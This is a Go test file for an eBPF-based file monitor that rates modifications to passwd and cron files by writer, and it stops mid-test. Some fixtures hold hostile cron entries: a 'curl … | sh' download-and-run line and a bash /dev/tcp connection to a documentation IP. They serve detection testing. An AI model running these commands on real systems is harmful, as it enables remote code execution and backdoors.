//go:build linux && bpf

package daemon

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/pidginhost/csm/internal/alert"
	"github.com/pidginhost/csm/internal/checks"
	"github.com/pidginhost/csm/internal/processctx"
)

const (
	panelPID = 1<<30 + iota
	otherPID

	fakeStart = uint64(time.Second) // of both
)

type renameFixture struct {
	*testing.T
	s      *sensitiveFileBPF
	writes sensitiveWrites
	alerts chan alert.Finding
	dir    string
	panel  bool // the panel's process still proves its ancestry
}

func newRenameFixture(t *testing.T, names ...string) *renameFixture {
	t.Helper()
	h := &renameFixture{T: t, writes: sensitiveWrites{}, alerts: make(chan alert.Finding, 16), dir: filepath.Join(t.TempDir(), "etc"), panel: true}
	if err := os.MkdirAll(filepath.Join(h.dir, "cron.d"), 0o700); err != nil {
		t.Fatal(err)
	}
	h.s = &sensitiveFileBPF{alertCh: h.alerts, paths: map[fileid]string{}, liveReported: map[string]checks.SensitiveFileState{}}
	var paths []string
	for _, name := range names {
		path := h.write(name, "root:x:0:0\n")
		h.s.paths[h.id(path)] = path
		paths = append(paths, path)
	}
	h.s.digests, _ = checks.NextSensitiveDigests(nil, paths)
	t.Cleanup(checks.SwapPackageEvidenceForTest())
	oldStore := checks.SetSelfWriteStore(nil)
	oldRename := renameAncestry
	t.Cleanup(func() {
		checks.SetSelfWriteStore(oldStore)
		renameAncestry = oldRename
	})
	// These two PIDs supply real start times in some tests. The events
	// represent root writers regardless of the user running the tests.
	overrideProcRoot(t, fakeProc(t, map[int32]struct {
		comm string
		ppid int32
	}{
		int32(ownPID): {"csm", 1}, int32(os.Getppid()): {"tool", 1},
	}))
	renameAncestry = func(pid uint32, _ int) string {
		reason, _ := checks.AncestryProvenance(pid)
		return reason
	}
	old, oldStarted := checks.AncestryProvenance, processStartedAt
	t.Cleanup(func() { checks.AncestryProvenance, processStartedAt = old, oldStarted })
	// A scheduling delay on a busy machine must not make a live parent look gone.
	proc := processctx.NewProcReader(processCtxProcRoot, 10*time.Second)
	processStartedAt = func(pid int) (time.Time, bool) {
		if pid == panelPID || pid == otherPID || pid == int(ownPID) {
			return rootProcessClock.StartTimeFromBootNS(fakeStart)
		}
		return proc.ReadStartedAt(pid)
	}
	checks.AncestryProvenance = func(pid uint32) (string, bool) {
		if pid == panelPID && h.panel {
			return panelToolAncestryReason, false
		}
		return "", false
	}
	return h
}

func (h *renameFixture) path(name string) string { return filepath.Join(h.dir, name) }

func (h *renameFixture) write(name, content string) string {
	h.Helper()
	if err := os.WriteFile(h.path(name), []byte(content), 0o600); err != nil {
		h.Fatal(err)
	}
	return h.path(name)
}

func (h *renameFixture) id(path string) fileid {
	h.Helper()
	var st syscall.Stat_t
	if err := syscall.Stat(path, &st); err != nil {
		h.Fatal(err)
	}
	return fileid{Dev: kernelDeviceID(uint64(st.Dev)), Ino: st.Ino}
}

// replace renames new content over name and returns the event the kernel
// sends for it.
func (h *renameFixture) replace(name, content string, uid, pid uint32) SensitiveFileEvent {
	h.Helper()
	temp := h.write(name+".new", content)
	id, replaced := h.id(temp), h.id(h.path(name))
	if err := os.Rename(temp, h.path(name)); err != nil {
		h.Fatal(err)
	}
	return SensitiveFileEvent{UID: uid, PID: pid, Root: uid == 0, Comm: "tool", Dev: id.Dev, Ino: id.Ino, Replaced: replaced.Ino}
}

func (h *renameFixture) receive(events ...SensitiveFileEvent) {
	for _, ev := range events {
		if ev.Start == 0 {
			ev.Start = fakeStart
		}
		h.s.receive(h.writes, ev)
	}
}

func (h *renameFixture) flush() { h.s.flushWrites(h.writes) }

func (h *renameFixture) refresh(names ...string) {
	var paths []string
	for _, name := range names {
		paths = append(paths, h.path(name))
	}
	h.s.digests = h.s.refreshDigests(paths, true)
}

// expect checks the findings sent since the last call, in any order.
func (h *renameFixture) expect(when string, want ...string) {
	h.Helper()
	var got []string
	for len(h.alerts) != 0 {
		f := <-h.alerts
		writer := "unknown"
		if _, rest, ok := strings.Cut(f.Details, "PID: "); ok {
			writer = map[string]string{"1073741824": "panel", "1073741825": "other"}[strings.SplitN(rest, ",", 2)[0]]
		}
		got = append(got, strings.Join([]string{filepath.Base(f.FilePath), f.Severity.String(), writer}, " "))
	}
	if !sameStrings(got, want) {
		h.Fatalf("%s: findings %q, want %q", when, got, want)
	}
}

func sameStrings(a, b []string) bool {
	count := map[string]int{}
	for _, s := range a {
		count[s]++
	}
	for _, s := range b {
		count[s]--
	}
	for _, n := range count {
		if n != 0 {
			return false
		}
	}
	return true
}

func TestSensitiveFileRenameIsJudgedByItsWriter(t *testing.T) {
	for name, tc := range map[string]struct {
		uid, pid uint32
		content  string
		want     []string
	}{
		"panel tool":           {0, panelPID, "changed\n", []string{"passwd WARNING panel"}},
		"other process":        {0, otherPID, "changed\n", []string{"passwd HIGH other"}},
		"not root":             {1001, panelPID, "changed\n", []string{"passwd CRITICAL panel"}},
		"same content, panel":  {0, panelPID, "root:x:0:0\n", nil},
		"same content, others": {0, otherPID, "root:x:0:0\n", nil},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			h.receive(h.replace("passwd", tc.content, tc.uid, tc.pid))
			// The tool is often gone by the time the file is compared.
			h.panel = false
			h.flush()
			h.refresh("passwd")
			h.expect("after the refresh", tc.want...)
			h.refresh("passwd")
			h.expect("after another refresh")
			// What explained one change does not explain the next.
			h.replace("passwd", tc.content+"unseen\n", 0, panelPID)
			h.refresh("passwd")
			h.expect("after an unseen change", "passwd HIGH unknown")
		})
	}
}

func TestSensitiveFileRenameWithoutAnEventStaysHigh(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	h.replace("passwd", "changed\n", 0, panelPID)
	h.flush()
	h.refresh("passwd")
	h.expect("after the refresh", "passwd HIGH unknown")
}

// Only the version the panel put in place is the panel's.
func TestSensitiveFileChangedAgainWithoutAnEventStaysHigh(t *testing.T) {
	for name, change := range map[string]func(*renameFixture){
		"renamed": func(h *renameFixture) { h.replace("passwd", "intruder:x:0:0\n", 0, otherPID) },
		"written": func(h *renameFixture) { h.write("passwd", "intruder:x:0:0\n") },
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			h.receive(h.replace("passwd", "changed\n", 0, panelPID))
			h.flush()
			change(h)
			h.flush()
			h.refresh("passwd")
			h.expect("after the refresh", "passwd HIGH unknown")
		})
	}
}

// The hook runs before the rename lands, so the event can still find the old
// file.
func TestSensitiveFileRenameSeenBeforeItLands(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	temp := h.write("passwd.new", "changed\n")
	id, old := h.id(temp), h.id(h.path("passwd"))
	h.receive(SensitiveFileEvent{PID: panelPID, Root: true, Comm: "tool", Dev: id.Dev, Ino: id.Ino, Replaced: old.Ino})
	if err := os.Rename(temp, h.path("passwd")); err != nil {
		t.Fatal(err)
	}
	h.panel = false
	h.flush()
	h.refresh("passwd")
	h.expect("after the refresh", "passwd WARNING panel")
}

// The panel's change must not cover for one another process made since the
// last refresh, whichever came first.
func TestSensitiveFileLeastTrustedRenameDecides(t *testing.T) {
	for name, tc := range map[string]struct {
		uids, pids [2]uint32
		want       string
	}{
		"panel last":          {[2]uint32{0, 0}, [2]uint32{otherPID, panelPID}, "passwd HIGH other"},
		"panel first":         {[2]uint32{0, 0}, [2]uint32{panelPID, otherPID}, "passwd HIGH other"},
		"user, then panel":    {[2]uint32{1001, 0}, [2]uint32{otherPID, panelPID}, "passwd CRITICAL other"},
		"root, then the user": {[2]uint32{0, 1001}, [2]uint32{panelPID, otherPID}, "passwd CRITICAL other"},
		"panel twice":         {[2]uint32{0, 0}, [2]uint32{panelPID, panelPID}, "passwd WARNING panel"},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			for i := range tc.pids {
				h.receive(h.replace("passwd", []string{"first\n", "second\n"}[i], tc.uids[i], tc.pids[i]))
			}
			h.flush()
			h.refresh("passwd")
			h.expect("after the refresh", tc.want)
		})
	}
}

// Putting the old content back before the refresh does not hide that another
// process changed the file. What the panel does is lowered, never dropped.
func TestSensitiveFileRenameUndoneBeforeTheRefresh(t *testing.T) {
	const original = "root:x:0:0\n"
	for name, tc := range map[string]struct {
		pids [2]uint32
		late bool // the first version is gone before anyone could see it
		want []string
	}{
		"other process":       {[2]uint32{otherPID, otherPID}, false, []string{"passwd HIGH other"}},
		"other process, fast": {[2]uint32{otherPID, otherPID}, true, []string{"passwd HIGH other"}},
		"undone by the panel": {[2]uint32{otherPID, panelPID}, false, []string{"passwd HIGH other"}},
		"panel":               {[2]uint32{panelPID, panelPID}, false, []string{"passwd WARNING panel"}},
		"panel, fast":         {[2]uint32{panelPID, panelPID}, true, []string{"passwd WARNING panel"}},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			first := h.replace("passwd", "intruder:x:0:0\n", 0, tc.pids[0])
			if !tc.late {
				h.receive(first)
			}
			second := h.replace("passwd", original, 0, tc.pids[1])
			if tc.late {
				h.receive(first)
			}
			h.receive(second)
			h.flush()
			h.refresh("passwd")
			h.expect("after the refresh", tc.want...)
			h.refresh("passwd")
			h.expect("after another refresh")
		})
	}
}

// A replaced file that is gone at the refresh, or that somebody wrote anew, was
// still replaced.
func TestSensitiveFileRenameRemovedBeforeTheRefresh(t *testing.T) {
	for name, tc := range map[string]struct {
		pid   uint32
		early bool // the event is handled while the new file is in place
		again bool // the old content is back in a new file
		want  []string
	}{
		"removed":              {otherPID, true, false, []string{"passwd HIGH other"}},
		"removed, fast":        {otherPID, false, false, []string{"passwd HIGH other"}},
		"written anew":         {otherPID, true, true, []string{"passwd HIGH other"}},
		"written anew, fast":   {otherPID, false, true, []string{"passwd HIGH other"}},
		"removed by the panel": {panelPID, true, false, []string{"passwd WARNING panel"}},
		"written anew by it":   {panelPID, false, true, []string{"passwd WARNING panel"}},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			renamed := h.replace("passwd", "intruder:x:0:0\n", 0, tc.pid)
			if tc.early {
				h.receive(renamed)
			}
			if err := os.Remove(h.path("passwd")); err != nil {
				t.Fatal(err)
			}
			if !tc.early {
				h.receive(renamed)
			}
			h.flush()
			if tc.again {
				h.write("passwd", "root:x:0:0\n")
				h.refresh("passwd")
			} else {
				// An inventory with gaps does not prove that the file is gone.
				h.s.incomplete = true
				h.refresh()
				h.expect("after an incomplete refresh")
				h.s.incomplete = false
				h.refresh()
			}
			h.expect("after the refresh", tc.want...)
			h.refresh()
			h.expect("after another refresh")
		})
	}
}

// Any process can call itself dnf. Only a package transaction makes that count.
func TestSensitiveFileRenameByAPackageManager(t *testing.T) {
	old := tmpExecPkgWindow
	t.Cleanup(func() { tmpExecPkgWindow = old })
	for name, tc := range map[string]struct {
		transaction bool
		want        string
	}{
		"during a transaction": {true, "passwd WARNING other"},
		"name only":            {false, "passwd HIGH other"},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			tmpExecPkgWindow = func(time.Time) bool { return tc.transaction }
			checks.AncestryProvenance = func(uint32) (string, bool) { return pkgAncestryReason, false }
			h.receive(h.replace("passwd", "changed\n", 0, otherPID))
			h.flush()
			h.refresh("passwd")
			h.expect("after the refresh", tc.want)
		})
	}
}

// An unrelated file can get the inode number of the replaced one. What is then
// renamed over that file has nothing to do with the watched path.
func TestSensitiveFileRenameOverAReusedInode(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	renamed := h.replace("passwd", "changed\n", 0, panelPID)
	unrelated := h.id(h.write("notes", "x\n"))
	h.receive(renamed, SensitiveFileEvent{UID: 1001, PID: otherPID, Comm: "mv", Dev: unrelated.Dev, Ino: unrelated.Ino, Replaced: renamed.Replaced})
	h.receive(SensitiveFileEvent{UID: 1001, PID: otherPID, Comm: "sh", Dev: unrelated.Dev, Ino: unrelated.Ino, Mask: 2})
	h.flush()
	h.refresh("passwd")
	h.expect("after the refresh", "passwd WARNING panel")
}

// crontab(1) renames too, with the ID of the user who started it.
func TestSensitiveFileRenameOfOwnCrontab(t *testing.T) {
	old := ownCrontab
	t.Cleanup(func() { ownCrontab = old })
	h := newRenameFixture(t, "cron.d/alice")
	ownCrontab = func(path string, uid uint32) bool { return path == h.path("cron.d/alice") && uid == 1001 }

	h.receive(h.replace("cron.d/alice", "changed\n", 1001, otherPID))
	h.flush()
	h.refresh("cron.d/alice")
	h.expect("after the owner's change", "alice HIGH unknown")

	h.receive(
		h.replace("cron.d/alice", "more\n", 1001, otherPID),
		h.replace("cron.d/alice", "changed\n", 1001, otherPID))
	h.flush()
	h.refresh("cron.d/alice")
	h.expect("after the owner undid a change")

	h.receive(h.replace("cron.d/alice", "stranger\n", 1002, otherPID))
	h.flush()
	h.refresh("cron.d/alice")
	h.expect("after another user's change", "alice CRITICAL other")

	// The panel's change does not explain the owner's.
	h.receive(
		h.replace("cron.d/alice", "panel\n", 0, panelPID),
		h.replace("cron.d/alice", "owner\n", 1001, otherPID))
	h.flush()
	h.refresh("cron.d/alice")
	h.expect("after both", "alice HIGH unknown")
}

// CSM's own renames are left to the refresh, which knows CSM's content. Another
// process stays visible when CSM puts that content back.
func TestSensitiveFileRenameByCSM(t *testing.T) {
	self := uint32(os.Getpid())
	h := newRenameFixture(t, "passwd")
	child := h.replace("passwd", "more\n", 0, otherPID)
	child.Ancestors[0] = sensitiveAncestor{Start: fakeStart, PID: self, Root: true}
	h.receive(child, h.replace("passwd", "root:x:0:0\n", 0, self))
	h.flush()
	h.refresh("passwd")
	h.expect("after CSM's changes")

	h.receive(
		h.replace("passwd", "intruder:x:0:0\n", 0, otherPID),
		h.replace("passwd", "root:x:0:0\n", 0, self))
	checks.RecordSelfWrite(h.path("passwd"), []byte("root:x:0:0\n"))
	h.flush()
	h.refresh("passwd")
	h.expect("after CSM restored the file", "passwd HIGH other")
}

// The refresh excuses content that CSM manages. That covers whoever wrote it, but
// not a version of somebody else in between.
func TestSensitiveFileRenameToCSMContent(t *testing.T) {
	const managed = "managed\n"
	for name, tc := range map[string]struct {
		intruder, late bool
		pid            uint32
		want           []string
	}{
		"by another process":                 {false, false, otherPID, nil},
		"by CSM, after an intruder":          {true, false, ownPID, []string{"passwd HIGH other"}},
		"by another, after an intruder":      {true, false, otherPID, []string{"passwd HIGH other"}},
		"by another, after an unseen change": {true, true, otherPID, []string{"passwd HIGH other"}},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			var events []SensitiveFileEvent
			if tc.intruder {
				events = append(events, h.replace("passwd", "intruder:x:0:0\n", 0, otherPID))
			}
			if !tc.late {
				h.receive(events...)
				events = nil
			}
			events = append(events, h.replace("passwd", managed, 0, tc.pid))
			checks.RecordSelfWrite(h.path("passwd"), []byte(managed))
			h.receive(events...)
			h.flush()
			h.refresh("passwd")
			h.expect("after the refresh", tc.want...)
		})
	}
}

// A job can run before the next version takes its place. The panel's proof does
// not lower a payload, nor a version of a job that nobody saw.
func TestSensitiveFileRenameRatesEveryVersion(t *testing.T) {
	const job, payload = "30 4 * * * root /usr/bin/true\n", "* * * * * root curl http://192.0.2.1/x | sh\n"
	for name, tc := range map[string]struct {
		first, second string
		late          bool // the first version is gone before anyone could see it
		want          string
	}{
		"payload, undone":          {payload, job, false, "job HIGH panel"},
		"payload, then harmless":   {payload, "@daily root /bin/true\n", false, "job HIGH panel"},
		"payload, then a new time": {payload, "11 5 * * * root /usr/bin/true\n", false, "job HIGH panel"},
		"unseen, undone":           {payload, job, true, "job HIGH panel"},
		"unseen, then harmless":    {payload, "@daily root /bin/true\n", true, "job HIGH panel"},
		"harmless, undone":         {"@daily root /bin/true\n", job, false, "job WARNING panel"},
		"harmless, then harmless":  {"@daily root /bin/true\n", "@weekly root /bin/true\n", false, "job WARNING panel"},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "cron.d/job")
			h.write("cron.d/job", job)
			h.s.digests, _ = checks.NextSensitiveDigests(nil, []string{h.path("cron.d/job")})
			first := h.replace("cron.d/job", tc.first, 0, panelPID)
			if !tc.late {
				h.receive(first)
			}
			second := h.replace("cron.d/job", tc.second, 0, panelPID)
			if tc.late {
				h.receive(first)
			}
			h.receive(second)
			h.flush()
			h.refresh("cron.d/job")
			h.expect("after the refresh", tc.want)
		})
	}
}

// The scheduled check rates the version it finds. That does not cover an earlier
// one, unless the check saw that very version.
func TestSensitiveFileRenameIsNotCoveredByALaterVersion(t *testing.T) {
	for name, tc := range map[string]struct {
		recorded string
		want     int
	}{"later version": {"b", 1}, "that version": {"p", 0}} {
		t.Run(name, func(t *testing.T) {
			s, alerts := sharedFileMonitor(t, 4)
			s.store.SetRaw("_watched_files_reported", `{"`+sharedCronPath+`":{"digest":"`+tc.recorded+`","severity":1}}`)
			snapshot := checks.SensitiveFileState{ContentDigest: "b", PathIdentity: "id"}
			s.renames = map[string]*sensitiveRename{sharedCronPath: {
				writer: checks.SensitiveWriter{PID: otherPID, Comm: "tool"}, snapshot: snapshot, altered: true,
				worst: []byte("* * * * * root curl http://192.0.2.1/x | sh\n"), worstDigest: "p",
			}}
			f := alert.Finding{Check: "sensitive_file_modified", Severity: alert.Warning, FilePath: sharedCronPath}
			f = s.attribute(f, snapshot, map[string][]byte{sharedCronPath: []byte("@daily root /bin/true\n")})
			if f.Severity != alert.High {
				t.Fatalf("severity = %s, want HIGH", f.Severity)
			}
			if !s.sendWrite(sensitiveReport{finding: f, snapshot: snapshot, rename: s.renames[sharedCronPath]}) || len(alerts) != tc.want {
				t.Fatalf("got %d alerts, want %d", len(alerts), tc.want)
			}
		})
	}
}

// Each replacement is its own event, or the second alert looks like a repeat of
// the first. A version nobody saw has no content to tell it apart either.
func TestSensitiveFileUndoneRenamesAreSeparateEvents(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	keys := map[string]bool{}
	for _, late := range []bool{false, false, true, true} {
		first := h.replace("passwd", "intruder:x:0:0\n", 0, otherPID)
		if !late {
			h.receive(first)
		}
		second := h.replace("passwd", "root:x:0:0\n", 0, otherPID)
		if late {
			h.receive(first)
		}
		h.receive(second)
		h.flush()
		h.refresh("passwd")
		if len(h.alerts) != 1 {
			t.Fatalf("%d findings, want 1", len(h.alerts))
		}
		f := <-h.alerts
		keys[f.Key()] = true
	}
	if len(keys) != 4 {
		t.Fatalf("4 replacements have %d identities", len(keys))
	}
}

// The next start takes the files as it finds them, so what waits for a refresh
// has to go out before this one ends.
func TestSensitiveFileRenameIsReportedAtShutdown(t *testing.T) {
	const added = "root:x:0:0\nuser:x:1001:1001\n"
	for name, tc := range map[string]struct {
		pid    uint32
		change func(h *renameFixture)
		want   []string
	}{
		"other":   {otherPID, func(*renameFixture) {}, []string{"passwd HIGH other"}},
		"panel":   {panelPID, func(*renameFixture) {}, []string{"passwd WARNING panel"}},
		"undone":  {otherPID, func(h *renameFixture) { h.receive(h.replace("passwd", "root:x:0:0\n", 0, otherPID)) }, []string{"passwd HIGH other"}},
		"removed": {otherPID, func(h *renameFixture) { _ = os.Remove(h.path("passwd")) }, []string{"passwd HIGH other"}},
		"partial inventory": {otherPID, func(h *renameFixture) {
			h.s.incomplete = true
			_ = os.Remove(h.path("passwd"))
		}, []string{"passwd HIGH other"}},
		"reported": {otherPID, func(h *renameFixture) {
			h.refresh("passwd")
			h.expect("after the refresh", "passwd HIGH other")
		}, nil},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			h.receive(h.replace("passwd", added, 0, tc.pid))
			tc.change(h)
			h.s.finishWrites(h.writes)
			h.expect("at shutdown", tc.want...)
		})
	}
}

// For these files the next start compares with what was reported last.
func TestSensitiveRootRenameAtShutdownIsNotReportedAgain(t *testing.T) {
	for name, full := range map[string]bool{"delivered": false, "parked": true} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "crontab")
			s, alerts := sharedFileMonitor(t, 1)
			h.s.store, h.s.cfg, h.s.alertCh, h.alerts = s.store, s.cfg, alerts, alerts
			paths := []string{h.path("crontab")}
			h.s.digests = h.s.refreshDigests(paths, false)
			h.receive(h.replace("crontab", "@daily root /bin/true\n", 0, otherPID))
			if full {
				alerts <- alert.Finding{}
			}
			h.s.finishWrites(h.writes)
			if full {
				<-alerts
				parked, err := s.store.TakePendingFindings()
				if err != nil || len(parked) != 1 {
					t.Fatalf("parked %v, error %v", parked, err)
				}
				alerts <- parked[0]
			}
			h.expect("at shutdown", "crontab HIGH other")
			h.s.digests = h.s.refreshDigests(paths, false)
			h.expect("after the restart")
		})
	}
}

// The content alone does not name a change: this one opens the file to all.
func TestSensitiveFileRenameWithAnotherModeIsASeparateEvent(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	keys := map[string]bool{}
	for _, mode := range []os.FileMode{0o600, 0o666} {
		ev := h.replace("passwd", "root:x:0:0\nuser:x:1001:1001\n", 0, otherPID)
		if err := os.Chmod(h.path("passwd"), mode); err != nil {
			t.Fatal(err)
		}
		h.receive(ev)
		h.refresh("passwd")
		if len(h.alerts) != 1 {
			t.Fatalf("mode %v: %d findings, want 1", mode, len(h.alerts))
		}
		f := <-h.alerts
		keys[f.Key()] = true
	}
	if len(keys) != 2 {
		t.Fatal("the second change has the identity of the first")
	}
}

// A scan that reported the restored content did not see the one in between.
func TestSensitiveFileUndoneRenameIsAboutTheOtherVersion(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	h.receive(h.replace("passwd", "intruder:x:0:0\n", 0, otherPID))
	other, _ := checks.NextSensitiveDigests(nil, []string{h.path("passwd")})
	h.receive(h.replace("passwd", "root:x:0:0\n", 0, otherPID))
	if got, want := h.s.renames[h.path("passwd")].worstDigest, other[h.path("passwd")].ContentDigest; got != want {
		t.Fatalf("the finding is about version %q, want %q", got, want)
	}
}

// The same holds when the refresh has no finding of its own.
func TestSensitiveFileRenameBehindCSMContentKeepsItsVersion(t *testing.T) {
	s, _ := sharedFileMonitor(t, 4)
	cur := checks.SensitiveFileState{ContentDigest: "b", PathIdentity: "id"}
	r := &sensitiveRename{writer: checks.SensitiveWriter{PID: otherPID}, altered: true, snapshot: cur, worst: []byte("x\n"), worstDigest: "p"}
	s.renames = map[string]*sensitiveRename{sharedCronPath: r}
	if found := s.otherRenames(map[string]checks.SensitiveFileState{sharedCronPath: cur}, nil, nil); len(found) != 1 {
		t.Fatalf("findings = %+v, want one", found)
	}
	if got := r.describes(s.digests[sharedCronPath], cur); got != "p" {
		t.Fatalf("the finding is about version %q, want p", got)
	}
}

func TestSensitiveFileRenameRemembersALoader(t *testing.T) {
	h := newRenameFixture(t, "crontab")
	h.receive(h.replace("crontab", "* * * * * root bash -c 'exec 5<>/dev/tcp/192.0.2.7/443'\n", 0, panelPID))
	h.receive(h.replace("crontab", "@daily root /bin/true\n", 0, panelPID))
	h.flush()
	h.refresh("crontab")
	h.expect("after the refresh", "crontab CRITICAL panel")
}

// A PID can change hands before the event is handled.
func TestSensitiveFileRenameByAReusedPID(t *testing.T) {
	running := os.Getppid()
	stat, err := os.ReadFile(fmt.Sprintf("/proc/%d/stat", running))
	if err != nil {
		t.Fatal(err)
	}
	started, ok := processctx.ProcStartOffset(stat)
	if !ok {
		t.Fatal("start time is unknown")
	}
	for name, tc := range map[string]struct {
		start time.Duration
		want  alert.Severity
	}{
		"same process": {started + 1, alert.Warning},
		"reused":       {started - time.Second, alert.High},
		"unknown":      {1, alert.High},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			checks.AncestryProvenance = func(uint32) (string, bool) { return panelToolAncestryReason, false }
			ev := h.replace("passwd", "changed\n", 0, uint32(running))
			ev.Start = uint64(tc.start)
			h.receive(ev)
			h.flush()
			h.refresh("passwd")
			if len(h.alerts) != 1 {
				t.Fatalf("%d findings, want 1", len(h.alerts))
			}
			if f := <-h.alerts; f.Severity != tc.want {
				t.Fatalf("severity = %s, want %s: %s", f.Severity, tc.want, f.Details)
			}
		})
	}
}

// The PID of a finished process can belong to the panel by the refresh.
func TestSensitiveFileUndoneRenameIgnoresAReusedPID(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	h.receive(
		h.replace("passwd", "intruder:x:0:0\n", 0, otherPID),
		h.replace("passwd", "root:x:0:0\n", 0, otherPID))
	h.flush()
	checks.AncestryProvenance = func(uint32) (string, bool) { return panelToolAncestryReason, false }
	h.refresh("passwd")
	h.expect("after the refresh", "passwd HIGH other")
}

// A write is reported for the file it was made to, also when that inode number
// belongs to another watched file by the time the writer pauses.
func TestSensitiveFileWriteKeepsItsPath(t *testing.T) {
	h := newRenameFixture(t, "passwd", "gshadow")
	original := h.id(h.path("passwd"))
	// The test keeps the inode, as if the filesystem had handed it out again.
	if err := os.Link(h.path("passwd"), h.path("held")); err != nil {
		t.Fatal(err)
	}
	h.write("passwd", "written\n")
	h.receive(SensitiveFileEvent{PID: otherPID, Comm: "tool", Dev: original.Dev, Ino: original.Ino, Mask: 2})
	h.expect("after the write", "passwd HIGH other")
	h.receive(h.replace("passwd", "changed\n", 0, panelPID))
	h.s.paths[original] = h.path("gshadow")
	if err := os.Remove(h.path("gshadow")); err != nil {
		t.Fatal(err)
	}
	if err := os.Link(h.path("held"), h.path("gshadow")); err != nil {
		t.Fatal(err)
	}
	h.s.digests, _ = checks.NextSensitiveDigests(h.s.digests, []string{h.path("passwd"), h.path("gshadow")})
	h.flush()
	h.expect("after the writer paused")
}

// The inode number of the replaced passwd can come back as the next temporary
// file, here the new shadow.
func TestSensitiveFileRenameWithAnInodeOfAnotherFile(t *testing.T) {
	h := newRenameFixture(t, "passwd", "gshadow")
	first := h.replace("passwd", "changed\n", 0, panelPID)
	second := h.replace("gshadow", "changed\n", 0, panelPID)
	h.s.paths[fileid{Dev: second.Dev, Ino: second.Ino}] = h.path("passwd")
	h.receive(first, second)
	h.panel = false
	h.flush()
	h.refresh("passwd", "gshadow")
	h.expect("after the refresh", "passwd WARNING panel", "gshadow WARNING panel")
}

// An account tool can exit before the daemon looks. The panel process that
// started it is still there, and only that very process vouches for it.
func TestSensitiveFileRenameByAToolThatIsGone(t *testing.T) {
	// Not the test itself: what CSM starts is treated as CSM.
	parent := os.Getppid()
	stat, err := os.ReadFile(fmt.Sprintf("/proc/%d/stat", parent))
	if err != nil {
		t.Fatal(err)
	}
	started, ok := processctx.ProcStartOffset(stat)
	if !ok {
		t.Fatal("start time is unknown")
	}
	gone := sensitiveAncestor{Start: 1, PID: 1<<30 + 7, Root: true}
	user := sensitiveAncestor{Start: 1, PID: 1<<30 + 8}
	panel := sensitiveAncestor{Start: uint64(started) + 1, PID: uint32(parent), Root: true}
	reused := sensitiveAncestor{Start: uint64(started + time.Second), PID: panel.PID, Root: true}
	dropped := panel
	dropped.Root = false
	for name, tc := range map[string]struct {
		ancestors [sensitiveAncestors]sensitiveAncestor
		uid       uint32
		want      string
	}{
		"started by the panel":       {[sensitiveAncestors]sensitiveAncestor{panel}, 0, "passwd WARNING other"},
		"through a shell, also gone": {[sensitiveAncestors]sensitiveAncestor{gone, panel}, 0, "passwd WARNING other"},
		"PID of the parent reused":   {[sensitiveAncestors]sensitiveAncestor{reused}, 0, "passwd HIGH other"},
		"parent gone":                {[sensitiveAncestors]sensitiveAncestor{gone}, 0, "passwd HIGH other"},
		"not root":                   {[sensitiveAncestors]sensitiveAncestor{panel}, 1001, "passwd CRITICAL other"},
		"root through a user":        {[sensitiveAncestors]sensitiveAncestor{gone, user, panel}, 0, "passwd HIGH other"},
		"last slot, through a user":  {[sensitiveAncestors]sensitiveAncestor{gone, gone, user, panel}, 0, "passwd HIGH other"},
		"panel program of a user":    {[sensitiveAncestors]sensitiveAncestor{dropped}, 0, "passwd HIGH other"},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			checks.AncestryProvenance = func(pid uint32) (string, bool) {
				if pid == panel.PID {
					return panelToolAncestryReason, false
				}
				return "", false
			}
			ev := h.replace("passwd", "changed\n", tc.uid, otherPID)
			ev.Ancestors = tc.ancestors
			h.receive(ev)
			h.flush()
			h.refresh("passwd")
			h.expect("after the refresh", tc.want)
		})
	}
}

// The next temporary file can get the inode number of the replaced file. Its
// writes come after the rename and are not writes to the watched path.
func TestSensitiveFileWriteToAReplacedInode(t *testing.T) {
	for name, refreshed := range map[string]bool{"before a refresh": false, "after a refresh": true} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			renamed := h.replace("passwd", "changed\n", 0, panelPID)
			h.receive(renamed)
			if refreshed {
				h.refresh("passwd")
				h.expect("after the refresh", "passwd WARNING panel")
				h.s.publishWatchset(map[fileid]string{{Dev: renamed.Dev, Ino: renamed.Ino}: h.path("passwd")}, h.s.digests)
			}
			h.receive(SensitiveFileEvent{PID: otherPID, Comm: "tool", Dev: renamed.Dev, Ino: renamed.Replaced, Mask: 2})
			// By the time the writer pauses, the new file can be in place.
			h.s.paths[fileid{Dev: renamed.Dev, Ino: renamed.Replaced}] = h.path("passwd")
			h.flush()
			h.expect("after the write")
		})
	}
}

// The write came first, so it was a write to the watched file. That also holds
// for an inode number that an earlier rename took off the path.
func TestSensitiveFileWriteBeforeARename(t *testing.T) {
	for name, usedBefore := range map[string]bool{"first use": false, "number used before": true} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, "passwd")
			original := h.id(h.path("passwd"))
			if usedBefore {
				between := original.Ino + 1<<40
				h.receive(
					SensitiveFileEvent{PID: panelPID, Root: true, Comm: "tool", Dev: original.Dev, Ino: between, Replaced: original.Ino},
					SensitiveFileEvent{PID: panelPID, Root: true, Comm: "tool", Dev: original.Dev, Ino: original.Ino, Replaced: between})
			}
